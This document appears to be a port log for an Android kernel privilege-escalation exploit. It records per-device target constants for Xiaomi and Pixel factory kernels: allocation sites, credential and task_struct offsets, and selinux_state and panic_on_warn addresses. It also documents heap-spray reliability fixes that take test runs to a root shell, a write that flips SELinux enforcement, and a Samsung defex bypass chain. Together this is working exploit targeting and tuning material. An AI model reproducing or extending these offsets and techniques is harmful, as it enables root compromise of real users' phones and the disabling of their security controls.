# Port log

Per-gate evidence for every profile added to `conf/`. The procedure is
[`SKILL.md`](SKILL.md); this file is the record that it was followed.

A gate is only marked **pass** when it was actually run. F7–F11 were run
against the factory kernels in QEMU. Gates that need real userspace or
hardware (F12–F16) stay **pending**, and the README separates
`verified in QEMU` from `tested`.

Two things were run before the QEMU pass, and neither replaced a device run:

- `validate_conf.py` re-derives every constant from the factory `vmlinux` +
  BTF and diffs it against the conf.
- A throwaway x86 host build of `timer_p7a.c`, with the one `uname` line
  patched to accept `FAKE_REL`, was used to exercise `load_conf()` against
  every profile: `target` mode and `selfcheck` mode, plus a deliberately wrong
  banner to confirm it is refused. This checks the parser, the release match,
  the page-size check, the F6 invariants and the `target=` output — but it is
  **not** the aarch64 binary, and it does not touch a real kernel.

The shipped aarch64 binary was then run against the factory kernels in
`qemu-system-aarch64`: 18 of the 22 generic profiles pass F7–F11 there,
including every profile added for the Redmi Note 15/17 ports. The November
2026 Xiaomi batch adds 12 more profiles on top: 9 pass F7–F11 and 3 are
blocked by a missing `CONFIG_POSIX_CPU_TIMERS_TASK_WORK` (see
[the batch section](#xiaomi-2026-batch--12-factory-kernels-18-devices-nov-2026)).
Section [F14](#f14--qemu-mass-run) has the per-profile table and the
procedure. F12 and F13 need a device.

The Samsung pass additionally exercised the `--samsung fake` chain end to end
in QEMU, which is where [the `g_slide` regression](#samsung--g_slide-fix) was
found and fixed. That fix touches the shared code path, so it was re-checked
against generic 5.15 and 6.12 profiles as well.

Everything below was derived from the **factory `boot.img` of the exact build**
named in each section, never from a running device.

---

## Method

All profiles were produced with the same tools, kept out of the repository
in `/mnt/integral/timerroot-port/work/xi/`:

| tool | purpose |
|---|---|
| `get_hdr.py` | reads the `payload.bin` header via HTTP range requests |
| `fetch_part.py` | pulls one partition out of the OTA zip with 24 × 256 KiB range workers |
| `fetchvb.sh`, `fetchdtbo_all.sh` | same for `vendor_boot` / `dtbo` |
| `derive.py` | `timer_site`, `copy_process_low21`, kallsyms, BTF sizes |
| `sitecheck.py` | resolves *which* `kmem_cache_alloc*` call feeds `posix_timers_cache` / `task_struct_cachep` |
| `blobsim2.py` | `selinux_blob_off` from the runtime `CONFIG_LSM` registration order |
| `evidence.py` | regenerates the F2–F5 tables below straight from vmlinux + BTF |
| `validate_conf.py` | F6 invariants plus a cross-check of every conf against its vmlinux |

`unpack_bootimg`, `vmlinux-to-elf`, `bpftool`, `llvm-objdump`, `nm` from the
usual toolchain. No kernel source, no running device, no `slabinfo`.

The OTA zips are ~10 GB each, so they were read with HTTP range requests and
never downloaded whole; the extracted `boot.img` / `vendor_boot.img` /
`dtbo.img` / `vmlinux` stay outside the repository.

---

## Vulnerability check (F1 prerequisite)

`SKILL.md` requires the bug to still be present. For each kernel,
`begin_new_exec()` was disassembled and the call order checked. The fix moves
`posix_cpu_timers_exit()` past `de_thread()`; the vulnerable order still has
`exit_itimers()` afterwards.

| device | `begin_new_exec` call order | vulnerable |
|---|---|---|
| dada, iolite, kunzite, mist | `exec_mmap`, `exec_task_namespaces`, **`posix_cpu_timers_exit`**, `exit_itimers` | yes |
| flourite, lapis | `exec_mmap`, **`posix_cpu_timers_exit`**, `exit_itimers` | yes |
| lhasa, popsicle | `exec_task_namespaces`, **`posix_cpu_timers_exit`**, `exit_itimers` | yes |
| hongkong, madrid | `exec_mmap`, `exec_task_namespaces`, **`posix_cpu_timers_exit`**, `exit_itimers` | yes |
| Pixel 11 (cubs etc.) | `exec_mmap`, `exec_task_namespaces`, **`posix_cpu_timers_exit`**, `exit_itimers` | yes |
| Pixel 10 Pro (blazer, 6.12.81, 4K and 16K) | `exec_mmap`, `exec_task_namespaces`, **`posix_cpu_timers_exit`**, `exit_itimers` | yes |

Order at `begin_new_exec` is the whole exploit: the stale `k_itimer` is put on
the timerqueue, `exec_mmap`/`exec_task_namespaces` free and replace the mm and
the nsproxy, `posix_cpu_timers_exit` is the last user of the pids, and
`exit_itimers` is what happens *after* the timerqueue node was already dropped.
Keep `posix_cpu_timers_exit` before `exit_itimers` and the reclaimed slab is
still reachable.

---

## Shared derivations

These are the same reasoning on every device; the per-device values follow.

### `timer_site` (F3)

`posix_timers_cache` is `kmem_cache_create`d in `init_posix_timers()` /
`posixtimer_init()`, and the object is allocated in `do_timer_create()` (6.6 and
6.1) or `alloc_posix_timer()` (6.12 and 6.18). The call is identified **by the
sequence**, not by name: the register feeding `x0` is `adrp`+`ldr` from the
global that the init function stores `kmem_cache_create`'s return value into.
`sitecheck.py` does that dataflow for both globals and prints which one each
call site uses, which is how the 6.18 double-allocation in `do_timer_create`
(profiling vs normal path) was separated.

`timer_site` is the **return address** (`bl` + 4): the caller reloads `x0` there
and the exploit's planted fake timerqueue node is what that reload sees.

### `copy_process_low21` (F3)

The `task_struct` allocation is
`kmem_cache_alloc_node_noprof(task_struct_cachep, ...)`, reached from
`copy_process()` either directly (6.6, 6.12 — `dup_task_struct` is inlined) or
through a standalone `dup_task_struct` (6.1, 6.18). The constant is the low 21
bits of that return address, because the exploit scans trace records for a
21-bit match; on 6.1/6.18 the value was read from the `dup_task_struct` body,
which is where the call actually lives on those builds.

### `timer_alloc` and `timer_node_off` (F4)

`timer_alloc` is the `size` argument to the cache creation, read straight out of
the `mov w1, #…` that precedes the `bl`. `timer_node_off` is
`offsetof(struct k_itimer, it)` + `offsetof(struct cpu_timer, node)`, from BTF;
`struct cpu_timer` starts with `node`, so it is just `offsetof(k_itimer, it)`.
It is `0x78` everywhere except 6.18, where `k_itimer` grew a `rcuref`:

| family | `sizeof(k_itimer)` | `it` | node |
|---|---|---|---|
| 5.15 / 6.1 / 6.6 | `0x108` | `0x78` | `0x78` |
| 6.12 | `0x100` | `0x78` | `0x78` |
| 6.18 | `0x180` | `0xe0` | `0xe0` |

### `cred_*` / `fake_*` (F4)

All offsets come from BTF `struct cred` and the `cred_jar` creation:

```
cred_init: mov w1, #<sizeof cred>; mov w3, #SLAB_HWCACHE_ALIGN|…
```

The object size is `ALIGN(request, 64)`. The only structural difference between
the two layouts is `cred.usage`:

- **8-byte `atomic_long_t usage`** (6.6, 6.12, 6.18): `uid` at `+0x8`,
  `securebits` at `+0x28`, caps at `+0x30`, `security` at `+0x80`.
- **4-byte `atomic_t usage`** (5.15, 6.1): everything shifts down by 8: `uid`
  at `+0x4`, `securebits` at `+0x24`, caps at `+0x28`, `security` at `+0x78`.

`fake_cred_off` stays `0x18` on both because it is a property of the rb_node
erase (`node[0x10]` must fall outside the cred; `node[0x20]` is zeroed and must
land on a uid/gid word), not of the cred layout — see `SKILL.md` §5. The
`fake_*` fields are just `fake_cred_off + cred_<field>_off`, and
`fake_caps_off >= 0x28` avoids the `c[]` overlay colliding with `securebits`.

### `task_alloc_bytes` (F4)

`arch_task_struct_size` starts at `sizeof(struct task_struct)` (BTF) and
`task_struct_vendor_size_setup()` adds `android_arch_task_struct_size` from the
command line, **if the parameter is present**:

```
task_struct_vendor_size_setup:
  …
  bl memparse
  cmp x0, #0x500            ; max vendor ext: 0x500 on 6.18, 0x400 on 6.12/6.6
  b.ls …
  mov w9, #0x1280           ; sizeof(task_struct); 0x1440 on 6.12, 0x12c0 on 6.6
  add w8, w8, w9            ; arch_task_struct_size = vendor + sizeof
  str w8, [x9, #0xf0c]
```

The 6.6/6.1 kernels here all *have* the parameter support (the string is in
`.init.rodata`, `start_kernel` initialises `arch_task_struct_size` to `0x12c0`)
but their factory `boot`/`vendor_boot`/`dtbo` images never set it, so the value
stays `0x12c0`. The 6.12/6.18 images do set it (`=1024` for the 6.18, `=784`
for the Pixel 11), so those caches are bigger:

| family | `sizeof(task_struct)` | vendor ext | `task_alloc_bytes` |
|---|---|---|---|
| 5.15 | `0x1200` | — | `0x1200` |
| 6.1 | `0x12c0` | — | `0x12c0` |
| 6.6 | `0x12c0` | none in image | `0x12c0` |
| 6.18 | `0x1280` | `1024` | `0x1680` |
| 6.12 4G/5G (spinel/charoite/brussels) | `0x1440` | `512` | `0x1640` |
| 6.12 popsicle | `0x1440` | `1024` | `0x1840` |
| 6.12 Pixel 11 | `0x1440` | `784` | `0x1750` |

### `selinux_blob_off` (F5/§4)

This is the one constant that is *not* a kallsyms or BTF lookup, and it is the
one that was wrong in an earlier draft of these profiles. It is the offset of
`task_security_struct` inside the aggregate LSM cred blob, assigned by
`lsm_set_blob_sizes()` in **registration order**, i.e. the runtime
`CONFIG_LSM=` order, not link order:

```
for each lsm in order:
    ALIGN(total, 8)  -> blob->lsm_cred_off
    total += lsm_blob_sizes.lbs_cred
```

`blobsim2.py` reconstructs the order from `__start_lsm_info`/`__end_lsm_info`
plus the built-in `CONFIG_LSM` string, and reads each LSM's `lbs_cred` from its
`<lsm>_blob_sizes` object:

| family | effective order | `lbs_cred` | `selinux_blob_off` |
|---|---|---|---|
| 5.15 zephyr | capability, integrity, selinux | selinux 24 | `0x0` |
| 6.1 flourite/lapis | capability, integrity, selinux | selinux 24 | `0x0` |
| 6.6 dada/iolite/kunzite/mist | capability, selinux, bpf, integrity | selinux 24 | `0x0` |
| 6.12 charoite | capability, selinux, bpf | selinux 24 | `0x0` |
| 6.12 spinel/brussels | capability, **landlock 8**, safesetid, selinux, bpf | landlock 8 | `0x8` |
| 6.12 popsicle | capability, **landlock 8**, safesetid, selinux, bpf | landlock 8 | `0x8` |
| 6.18 lhasa/hongkong/madrid | capability, **landlock 11**, safesetid, selinux, bpf | landlock 11 → ALIGN(11,8)=16 | `0x10` |

The 6.1/6.6 kernels do **not** register a landlock cred blob (there is no
`landlock_blob_sizes` symbol at all, and landlock is absent from the effective
list), so SELinux is the first contributor and its offset is 0. Deriving this
from the `landlock,lockdown,...` string alone would have produced `0x8`/`0x10`
for the 6.6 kernels and corrupted the child's SID.

`selinux_state - 7` was re-validated on every kernel: BTF puts `enforcing` at
`+0` of `struct selinux_state`. On every profile except zephyr the symbol
immediately below `selinux_state - 8` is
`avc_latest_notify_update.notif_lock`, so the `-7` store lands on `enforcing`'s
low byte and not in the preceding lock. zephyr has no adjacent symbol: the
previous object is `sel_netport_hash`, `0x1800` lower, so the 8-byte store at
`selinux_state - 7` lands in padding (not inside another object).

---

## 6.18.21 — Xiaomi 18 Pro / Pro Max / Fold, Pad 9 Pro Max

### hongkong + madrid — `6.18.21-android17-5-g284297031c53-abogki555938958-4k`

- **F1** `hongkong` (Xiaomi 18 Pro) `OS4.0.29.0.XFRCNXM`; `madrid`
  (Xiaomi 18 Pro Max) `OS4.0.27.0.XEOCNXM`. Both 4K pages.
- **F2** kernel `sha256 0a3cf0d220490927ce1ee9db380adfdd20930fc0e602b97dd652d610bbe9d3fe`,
  byte-identical on both devices; 142 294 kallsyms symbols; `.BTF` present.
  `boot.img` sha256 `36fdd3bf…` (hongkong) / `3902bf21…` (madrid).
- **F3** `posixtimer_init` creates the cache with `size=0x180`; the object comes
  from `do_timer_create` via `bl kmem_cache_alloc_noprof` at
  `0xffffffc080211130` → **`timer_site = 0xffffffc080211134`**.
  `copy_process` → `bl kmem_cache_alloc_node_noprof` at `0xffffffc0800f4c0c`
  → **`copy_process_low21 = 0xf4c10`**.
- **F4** BTF: `cred` `0xb8` (uid `0x8`, euid `0x18`, caps `0x30`,
  security `0x80`); `task_struct` `0x1280`, cred `0x908`; `k_itimer` `0x180`,
  `it` `0xe0`. `cred_init` requests `0xb8` → object `0xc0`.
  `task_alloc_bytes = 0x1280 + 0x400 = 0x1680`.
- **F5** `selinux_state 0xffffffc082918630`, `panic_on_warn 0xffffffc08266bf10`,
  `root_user 0xffffffc082691388`, `init_user_ns 0xffffffc0826910d8`,
  `init_ucounts 0xffffffc082692f08`, `init_groups 0xffffffc082692a48`.
  `selinux_blob_off = 0x10` (landlock registers 11 bytes first).
- **F6** `validate_conf.py` cross-checks all six symbols, both call sites and
  the BTF sizes against the vmlinux: 0 errors. `--selfcheck`: 0 failures.

### lhasa + yingtian — `6.18.21-android17-5-g805aa6adea19-abogki565292102-4k`

- **F1** `lhasa` (Xiaomi 18 Fold) `OS4.0.26.0.XPNCNXM`; `yingtian`
  (Pad 9 Pro Max) `OS4.0.16.0.XBMCNXM`. `dump_display.fingerprint` in the
  vendor cmdline reads `lhasa:AndroidX/OS4.0.26.0.XPNCN:user`, which ties that
  image to the build. 4K pages.
- **F2** kernel `sha256 cde87cd70206f21db4359aa1148f5f68e693ffefb11108dffde99c07c8c5ad88`;
  145 896 symbols; BTF present.
- **F3** `alloc_posix_timer` calls `bl kmem_cache_alloc_noprof` at
  `0xffffffc0803a7268` → **`timer_site = 0xffffffc0803a726c`**. The function
  has a second alloc site at `…72cc`, but that one brackets the call with
  `current->alloc_tag` swaps (the `mem_alloc_profiling_key` path), so it is not
  the configured one.
  `copy_process` → `bl kmem_cache_alloc_node_noprof` at `0xffffffc0801f0068`
  → **`copy_process_low21 = 0x1f006c`**.
- **F4** same BTF layout as hongkong: `cred` `0xb8`, `task_struct` `0x1280`
  (cred `0x908`), `k_itimer` `0x180` (`it` `0xe0`).
  `task_alloc_bytes = 0x1680`.
- **F5** `selinux_state 0xffffffc082959630`, `panic_on_warn 0xffffffc0826abf10`,
  `root_user 0xffffffc0826d1388`, `init_user_ns 0xffffffc0826d10d8`,
  `init_ucounts 0xffffffc0826d2f08`, `init_groups 0xffffffc0826d2a48`.
  `selinux_blob_off = 0x10`.
- **F6** 0 errors, `--selfcheck` 0 failures. This is the only family where the
  worst-case object still fits: node `0x1ee0` + cred end `0x1fb0` < `0x2000`.

---

## 6.12.81 — Pixel 10 Pro, CP4A.261105.040.A1

November 2026 security update. First 6.12.81 profile, and the first Pixel
build in the tree that ships a 6.12 kernel: the Pixel 10 series moved off
6.6.127 onto 6.12.81 with this release.

### `6.12.81-android16-6-g4a1a020d156e-ab16388316-4k`

The `mustang` (Pixel 10 Pro XL) row in the supported-devices table stays
`untested`: this profile was derived from the `blazer` factory image only. The
two devices ship one signed build, but the kernel payload was not compared
against `mustang`'s own image the way the four 6.6.127 images were.

- **F1** `blazer` (Pixel 10 Pro), build `CP4A.261105.040.A1`,
  `android-info.txt` requires
  `board=rango|deepspace|frankel|blazer|mustang`. **4K pages.**
  `begin_new_exec` order:
  `exec_mmap` → `exec_task_namespaces` → **`posix_cpu_timers_exit`** →
  `exit_itimers` — vulnerable.
- **F2** `boot.img` `sha256 1de8708d83ee5f39c1717ee7cf1d5d3098e25874982157ffd3a34653a6cca792`;
  LZ4 payload `23337758d842c8babd0c97d68e54c2db871aa19adbe6dd05ded635467079c56d`;
  raw `Image` `e0c7240d40436d94000dcbae4dfd4a17ff67201021cdce019a46e5a9e9989e8c`;
  132 841 kallsyms symbols; BTF present. `vendor_boot.img`
  `sha256 3116de94d65aac2c29bc4dd2e679c07f72689400498e8c5169f86ecf9902c41a`,
  its vendor command line sets `android_arch_task_struct_size=784`.
- **F3** `init_posix_timers` creates the cache with `size=0x100`; the object
  is allocated in `alloc_posix_timer`, which has two
  `bl kmem_cache_alloc_noprof` sites, `…9398` and `…940c`. The second brackets
  the call with `current->alloc_tag` swaps (`mrs x20, SP_EL0` /
  `str x21, [x20,#0x50]`), so it is the profiling path; the configured one is
  `…9398` → **`timer_site = 0xffffffc0802c939c`**.
  `copy_process` inlines `dup_task_struct`: the first
  `bl kmem_cache_alloc_node_noprof` (x0 from `task_struct_cachep` at
  `0xffffffc0828997d0`) returns to `…9f78` → **`copy_process_low21 = 0xc9f78`**
  (`+0x144` into `copy_process`). The second (`…ac5c`, same cachep, `+0xe2c`)
  is the alloc-tag path and was rejected.
- **F4** BTF: `cred` `0xb8` (`usage` `0x0`/8B, uid `0x8`, euid `0x18`,
  cap `0x30`, security `0x80`); `task_struct` `0x1440`, cred `0x900`;
  `k_itimer` `0x100`, `it` `0x78` → `timer_node_off = 0x78` stays the default.
  `task_alloc_bytes = 0x1440 + 0x310 = 0x1750` — the vendor extension is
  `android_arch_task_struct_size=784` from `vendor_boot`, as on the Pixel 11.
  `cred_init` `mov w1,#0xb8` / flags `0x2110` → `cred_alloc = 0xc0`.
- **F5** `selinux_state 0xffffffc0828eb9a8`, `panic_on_warn 0xffffffc08263ade0`,
  `root_user 0xffffffc082662348`, `init_user_ns 0xffffffc0826620d0`,
  `init_ucounts 0xffffffc082663ce0`, `init_groups 0xffffffc082663810`.
  `selinux_state - 8` is `avc_latest_notif_update.notif_lock` and BTF puts
  `enforcing` at bit 0, so the `-7` store lands on `enforcing`.
  `selinux_blob_off = 0x8`: effective LSM order is
  `capability, landlock, safesetid, selinux, bpf` with `lbs_cred`
  landlock 8 / selinux 24, aggregate blob `0x20`.
- **F6** 0 errors, `--selfcheck` 0 failures. Worst case spills by `0x48` into
  the next object, the designed `run_plant()` retry.

### `6.12.81-android16-6-g4a1a020d156e-ab16388316-16k`

The same factory image also carries a standalone `kernel_16k`. Its release
string has **no `-4k` suffix**, so it is a distinct profile selected by page
size (both the app and `load_conf()` compare `page_size`).

- **F1** same build, 16K pages; `begin_new_exec` order is identical —
  vulnerable.
- **F2** `kernel_16k` `sha256 c57d40d38c258430290c0c428e82aa822adb4c7d25a32514dbe81899faf0ae09`;
  raw `Image` `efa65cbf3472a3cfdd57a8d666c76b9f9fa368898e7214d2365f5e619c7c7f50`;
  132 095 symbols; BTF present. Same `android_arch_task_struct_size=784`.
- **F3** here `dup_task_struct` is a **standalone function** (not inlined), so
  the task_struct site is read from its body: the first
  `bl kmem_cache_alloc_node_noprof` returns to `+0x54`
  → **`copy_process_low21 = 0xdfb48`**; the second (`…dff64`) is the
  alloc-tag path. `do_timer_create` allocates the timer:
  `bl kmem_cache_alloc_noprof` at `…86d0` → **`timer_site = 0xffffc000801f86d4`**
  (the `…8bb0` site is the alloc-tag path).
- **F4** BTF identical to the 4K build: `cred 0xb8`, `task_struct 0x1440`,
  `k_itimer 0x100`/`it 0x78`, `task_alloc_bytes 0x1750`.
- **F5** `selinux_state 0xffffc000828d99b8`, `panic_on_warn 0xffffc00082610de0`,
  `root_user 0xffffc0008263b348`, `init_user_ns 0xffffc0008263b0d0`,
  `init_ucounts 0xffffc0008263cce0`, `init_groups 0xffffc0008263c810`.
  Same LSM order and `selinux_blob_off = 0x8`.
- **F6** 0 errors, `--selfcheck` 0 failures. `slab_order = 0`,
  `slab_size = 0x4000`, `pcp_free = 0` as for the other 16K profile.

**F7–F11** — both page sizes booted in QEMU against the unmodified factory
`Image` and passed every gate on the **first attempt, no retry**
(`logs/mass-blazer.json`):

| profile | slabinfo | F7 | F8 | F9 | F10 | F11 |
|---|---|---|---|---|---|---|
| `…-ab16388316-4k` | pass | pass | pass | pass | pass | pass |
| `…-ab16388316-16k` | pass | pass | pass | pass | pass | pass |

`slabinfo` reported `posix_timers_cache` object `0x100` at order 1 (4K, 32
objects) and order 0 (16K, 64 objects), and `task_struct` `0x1780` — the
requested `0x1750` rounded up to the 64-byte `s->align`, exactly as for cubs.

`validate_conf.py` needed one fix to cover this pair: a 16K profile's release
string is a strict prefix of the 4K one, so the substring test matched the 4K
`vmlinux` and failed the 16K symbols. It now breaks the tie on the sibling raw
`Image`'s page size (the rule `mass.py` already used). With that, the whole
`conf/` suite still validates at 0 errors.

---

## 6.12.69 — Pixel 11 series

### `6.12.69-android16-6-g70777328ed0e-ab16108597-4k`

- **F1** `cubs` / `grizzly` / `kodiak` / `yogi` (Pixel 11, 11 Pro, 11 Pro XL,
  11 Pro Fold), builds `CD1A.261005.003` and `.b1`. 4K pages.
- **F2** all five `boot.img` variants unpack to the same kernel,
  `sha256 4417511834260f72c1b6a5bb9b9f809dfb6734b20fd7e8aa156c3c1f91f0f97b`
  (cubs, cubs-b1, grizzly, kodiak, yogi each verified separately); 131 885
  symbols; BTF present.
- **F3** cache creation `size=0x100`; `do_timer_create` has two
  `bl kmem_cache_alloc_noprof` sites, `…34fc` and `…3868`. The second also
  brackets the call with `current->alloc_tag` stores, so it is the profiling
  path; the configured one is `…34fc` → **`timer_site = 0xffffffc080363500`**.
  `copy_process` → `bl kmem_cache_alloc_node_noprof` at `…e7f78`
  → **`copy_process_low21 = 0xe7f7c`**.
- **F4** BTF: `cred` `0xb8`; `task_struct` `0x1440`, cred `0x900`;
  `k_itimer` `0x100`, `it` `0x78` → `timer_node_off = 0x78`.
  `task_alloc_bytes = 0x1440 + 0x310 = 0x1750` — the vendor extension here is
  `android_arch_task_struct_size=784`, from the vendor_boot dtb, not 1024.
- **F5** `selinux_state 0xffffffc082887890`, `panic_on_warn 0xffffffc0825dade0`,
  `root_user 0xffffffc082602170`, `init_user_ns 0xffffffc082601ef8`,
  `init_ucounts 0xffffffc082603b08`, `init_groups 0xffffffc082603638`.
  `selinux_blob_off = 0x8`.
- **F6** 0 errors, `--selfcheck` 0 failures. Worst case spills by `0x48` into
  the next object; `run_plant()` retries there by design.
- **F15 device gate (yogi, 2026-11-19) — slab-order mismatch, fixed:**
  the first hardware run stopped at
  `[base] made=512 site=… slide=… best=0 count=0` → `base calibration
  failed`.  The phone's `posix_timers_cache` is order 0 (16 objects / 1
  page); the profile declared order 1 (32 / 2), because QEMU validation
  forces `slub_min_order=1` to reproduce that assumption.  With the order-1
  filter, no timer-slab `mm_page_alloc` record matched and the base vote was
  empty.  Reproduced exactly in QEMU by booting the same factory `Image`
  without `slub_min_order=1`; that run prints the same `count=0` line.
  Two fixes:
  - the profile now records `slab_order=0` / `slab_size=4096`; and
  - `calibrate_base()` tries slab orders 0..3, keeps the strongest vote and
    logs `[!] slab geometry mismatch: conf ... device ...; using device
    geometry` before adapting, so a stale profile cannot hard-fail this way
    again.

  QEMU re-run on the order-0 boot with the old order-1 profile: mismatch
  logged, `[base] ... count=512 order=0`, plant `pair pfn` agree=1, child
  `resuid=0/0/0`, `ROOT_SHELL_OK`.  The rebuilt binary is
  `p7a/timer_p7a` (sha256 `4edece26…`) and the app asset.  The 6.12.81
  Pixel 11 profiles still declare order 1 and rely on the runtime detection
  until they get their own hardware run.  Hardware re-test pending.

- **F15 device gate (yogi, 2026-11-19) — spray burst drained before the
  free, fixed:** with base calibration working, every plant on hardware
  logged `free_seen=1 burst hit=0 after 15002ms`, three attempts, then
  `no successful plant -- parking without reap (zombie held)`.  The victim
  slab *is* freed (the trace shows its `mm_page_free`), but no spray
  allocation is in flight when that happens.

  Root cause is the spray schedule, not geometry.  `spray_thread()` sent a
  fixed `SPRAY_POST=10000` per thread in phase 2, and all of phase 1+2
  completed within tens of milliseconds of the plant starting.  The victim
  slab is freed later, inside the child's exec/exit path.  Worse, the pool
  capacity is small and bounded: an unprivileged process cannot raise
  `net.core.wmem_max`, so the socketpair queues accept only a limited
  number of skbs before every `send()` returns `EAGAIN`.  Measured in QEMU
  with Android's `wmem_max=212992`: successful sends stall around 57k and
  millions of later sends fail.  A flat-out burst therefore spends the
  whole capacity in a few milliseconds and then allocates nothing for the
  rest of the 15 s window — exactly the hardware symptom.  QEMU's default
  initramfs never hit it because its `wmem_max` is 16 MB and `SO_SNDBUF`
  was raised to 16 MB, so the queues never filled.

  Three fixes in `p7a/timer_p7a.c`:
  - Phase 2 now *waits* for the parent to see `mm_page_free` for the
    victim pfn (new `g_free_seen`) and only then spends its send budget, so
    the queue capacity is still unused at the only instant the page can be
    taken.  `SPRAY_PRE` dropped 2000 → 256 so phase 1 cannot consume that
    capacity up front.
  - The direct zero-write and permissive retry loops call `pool_reset()`
    per attempt.  Previously attempts 2 and 3 reused queues already
    saturated by attempt 1, so they sent only `EAGAIN` and could never
    reclaim.
  - The result line now logs `send ok=<n> err=<n>` (plus a `free at
    <ms>ms` line) so a starved burst is visible in the device log instead
    of presenting as a bare miss.

  QEMU validation of the fix: with `wmem_max` clamped to Android's 212992
  (the configuration that reproduced `burst hit=0 after 15002ms`),
  the run now logs `free at 1ms send ok=2048 err=0` then `burst hit=1
  after 47ms send ok=14526 err=0` and `ROOT_SHELL_OK`; the same holds with
  default buffers.  Order-0 geometry, 8 CPUs, uid 2000 and a 32k wmem_max
  were each ruled out separately — all of them pass.  `mass.py` gates for
  this profile, the 6.12.81 Pixel 11 set, 6.1.162 and 5.15.194 are all
  PASS; the four `samsung-*` `BOOT-FAIL` rows are pre-existing (that gate
  boots the tegu/blazer images with `qconf=` and never runs the binary —
  those profiles are only ever validated through an `--image` shim).
  The `pool_reset()` change was the one with real regression risk, since
  the Samsung endgame runs five plants back to back on the recycled pool:
  re-ran the s23fe shim under `--samsung fake` and all five stages
  (`defex_hash` ×3, `fake_uid`, `fake_euid`) hit on attempt 1
  (`burst hit=1`, `err=0`), the worker reported `resuid=0/0/0` and the
  chain stopped at `[ksu] ksud missing` / `KSU_MISSING` exactly as
  before.  Rebuilt binary `p7a/timer_p7a` sha256 `3d33c532…`.  Hardware
  re-test pending.

---

## 6.12.69 — Xiaomi 17 Pro Max

### popsicle — `6.12.69-android16-6-g43b5ab7e247d-abogki558343811-4k`

- **F1** `popsicle` (Xiaomi 17 Pro Max) `OS4.0.5.0.XPBCNXM`. 4K pages.
- **F2** kernel `sha256 f6cf6ea11ea55b989b551f97a7cc1f83368ba7d9367d6e1cbd86b1752e82c998`;
  133 626 symbols; BTF present.
- **F3** `init_posix_timers` creates the cache with `size=0x100`;
  `alloc_posix_timer` → `bl kmem_cache_alloc_noprof` at `0xffffffc080579aac`
  → **`timer_site = 0xffffffc080579ab0`**.
  `copy_process` → `bl kmem_cache_alloc_node_noprof` at `0xffffffc080191d38`
  → **`copy_process_low21 = 0x191d3c`**.
- **F4** BTF: `cred` `0xb8`; `task_struct` `0x1440`, cred `0x900`;
  `k_itimer` `0x100`, `it` `0x78`. `task_alloc_bytes = 0x1440 + 0x400 = 0x1840`
  (vendor extension is 1024 here, unlike the Pixel 11).
- **F5** `selinux_state 0xffffffc08289aba0`, `panic_on_warn 0xffffffc0825eade0`,
  `root_user 0xffffffc0826121f0`, `init_user_ns 0xffffffc082611f78`,
  `init_ucounts 0xffffffc082613b88`, `init_groups 0xffffffc0826136b8`.
  `selinux_blob_off = 0x8` (landlock contributes 8 bytes on 6.12).
- **F6** 0 errors, `--selfcheck` 0 failures.

The rest of the 17 series — `pudding`, `pandora`, `nezha`, `byron` — ship a
different kernel (`…-abogki561813157`), which is byte-identical across all four
(`sha256 ed9e27aa…`) and is already covered by the upstream profile
`conf/cve-2026-98260/6.12.69-android16-6-g43b5ab7e247d-abogki561813157-4k.conf`. Their
`boot.img`s were unpacked to confirm they match that payload, so no new profile
was needed.

---

## 6.6.118 — Xiaomi 15, Redmi Note 15 / 17

Four devices, two distinct text layouts. All four are 4K, `cred` `0xb8`,
`task_struct` `0x12c0` (cred `0x820`), `k_itimer` `0x108` (`it` `0x78`),
`copy_process_low21 0xab93c`, `task_alloc_bytes 0x12c0`, and
`selinux_blob_off 0x0` (no landlock cred blob).

| device | codename | build | kernel sha256 (16) | `timer_site` |
|---|---|---|---|---|
| Xiaomi 15 | `dada` | `OS3.0.307.0.WOCCNXM` | `3ea8e88cc67b206d` | `0xffffffc080195d94` |
| Redmi Note 17 Pro 5G | `iolite` | `OS3.0.314.0.WDQCNXM` | `1b79cadcee836a77` | `0xffffffc080195d94` |
| Redmi Note 15 5G | `kunzite` | `OS3.0.304.0.WPQCNXM` | `81181e8321e655ac` | `0xffffffc080195d48` |
| Redmi Note 17 5G | `mist` | `OS3.0.311.0.WPUCNXM` | `b7826ac3d30f03a7` | `0xffffffc080195d48` |

- **F2** 110 239 / 110 305 / 110 104 / 110 109 symbols respectively; BTF
  present on all four.
- **F3** `do_timer_create` → `bl kmem_cache_alloc` (note: the non-`_noprof`
  name on 6.6) at `site − 4`, cache `size=0x108`.
  `copy_process` → `bl kmem_cache_alloc_node` at `0xffffffc0800ab938`
  → `0xab93c`, identical on all four.
- **F4** `cred_init: mov w1, #0xb8` → object `0xc0`.
  `task_struct_vendor_size_setup` exists and adds `0x12c0` only when the
  parameter is present; none of these images sets it.
- **F5** dada/iolite: `selinux_state 0xffffffc08237a378`,
  `panic_on_warn 0xffffffc08212ae0c`, `root_user 0xffffffc08214f220`,
  `init_user_ns 0xffffffc08214ef90`, `init_ucounts 0xffffffc082150cf0`,
  `init_groups 0xffffffc082150780`.
  kunzite/mist: `selinux_state 0xffffffc08236a2e0`,
  `panic_on_warn 0xffffffc08211ae0c`, `root_user 0xffffffc08213f1e0`,
  `init_user_ns 0xffffffc08213ef50`, `init_ucounts 0xffffffc082140cb0`,
  `init_groups 0xffffffc082140740`. All six re-checked against each vmlinux.
- **F6** 0 errors and `--selfcheck` 0 failures on all four.

Note: `quyicheng03-boop/CVE-2026-98260-dada-android` is titled "dada" but was
built for `…-gb9cc6ec16bc8-abogki536571621`, i.e. **iolite** here. It is credited
as the source of the 6.6 slot count and the `free_slab` correlation, not as a
dada reference.

---

## 6.1.138 — Redmi Note 15 Pro series

### flourite — `6.1.138-android14-11-g0c3d559bcd85-ab14529422`

- **F1** `flourite` (Redmi Note 15 Pro+ 5G) `OS3.0.318.0.WPRCNXM`. 4K pages.
- **F2** kernel `sha256 97b2c53022e8c0bd0b279c4c592a196126a6eb0a93647c2957b39dcd5f2dc1c9`;
  101 741 symbols; BTF present.
- **F3** `init_posix_timers` → cache `size=0x108`; `do_timer_create` →
  `bl kmem_cache_alloc` at `0xffffffc008192088`
  → **`timer_site = 0xffffffc00819208c`** (note the 6.1 `__pi_` base
  `0xffffffc008…`). `copy_process` → `bl kmem_cache_alloc_node` at
  `0xffffffc0080ab67c` → **`copy_process_low21 = 0xab680`**.
- **F4** BTF: `cred` `0xb0` — **4-byte `usage`**, so uid `0x4`, euid `0x14`,
  caps `0x28`, security `0x78`; `task_struct` `0x12c0`, cred `0x838`;
  `k_itimer` `0x108`, `it` `0x78`. `cred_init: mov w1, #0xb0` → object `0xc0`.
